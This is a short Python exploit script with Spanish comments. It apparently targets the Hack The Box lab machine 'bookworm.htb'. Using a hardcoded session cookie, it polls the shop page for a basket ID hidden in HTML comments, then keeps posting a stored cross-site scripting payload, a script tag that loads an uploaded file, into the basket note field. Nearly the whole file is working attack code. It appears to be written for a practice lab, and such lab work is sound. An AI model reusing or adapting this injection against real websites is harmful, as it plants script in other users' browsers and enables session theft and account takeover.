#!/usr/bin/python3
import signal,sys,re, requests
from argparse import ArgumentParser

def exit_handler(sig, frame):
	print("\n[!] Saliendo de la aplicacion...")
	sys.exit(1)
	
#evento para controlar la salida de la aplicacion con Ctrl+C
signal.signal(signal.SIGINT, exit_handler)


cookies = {"session": "eyJmbGFzaE1lc3NhZ2UiOnt9LCJ1c2VyIjp7ImlkIjoxNCwibmFtZSI6InVzdWFyaW8iLCJhdmF0YXIiOiIvc3RhdGljL2ltZy91c2VyLnBuZyJ9fQ==", "session.sig": "hFaT1mf7PrM5LOxiCpN8lQeoXn0"}
headers = {"Cache-Control": "max-age=0", "Content-Type": "application/x-www-form-urlencoded"}

#busca identificador
def get_id():
    try:
        r = requests.get('http://bookworm.htb/shop', headers=headers, cookies=cookies)
        r.raise_for_status()
        identificador = re.search(r"<!-- (\d+) -->", r.text).group(1)
        return identificador
    except requests.exceptions.RequestException as e:
        print(f"Error en la obtencion del ID del usuario: {e}")
        sys.exit()
    except AttributeError as e:
        print("COMPRUBEA TU RESPUESTA CON NETCAT")
        sys.exit()

def send_malicious_request(identificador):
    try:
        data = {"quantity": "1", "note": "<script src=\"/static/img/uploads/14\"></script>"}
        
        if identificador != None:        
            url = f"http://bookworm.htb/basket/{identificador}/edit"
            print(f"Enviando contenido malicioso a --> {url}")
        
            r = requests.post(url, headers=headers, cookies=cookies, data=data)
            r.raise_for_status()
    except requests.exceptions.RequestException as ex:
        print(f"Error en en envio de datos: {ex}")
        sys.exit()

#usado para enconcrar identificador por fuerza bruta
def brute_force():
    identificador_anterior = 0
    while True:
        identificador = get_id()#se obtiene identificador
        
        if identificador_anterior != identificador or identificador_anterior == 0:
            send_malicious_request(identificador)
            identificador_anterior = identificador

if __name__ == '__main__':
    brute_force()
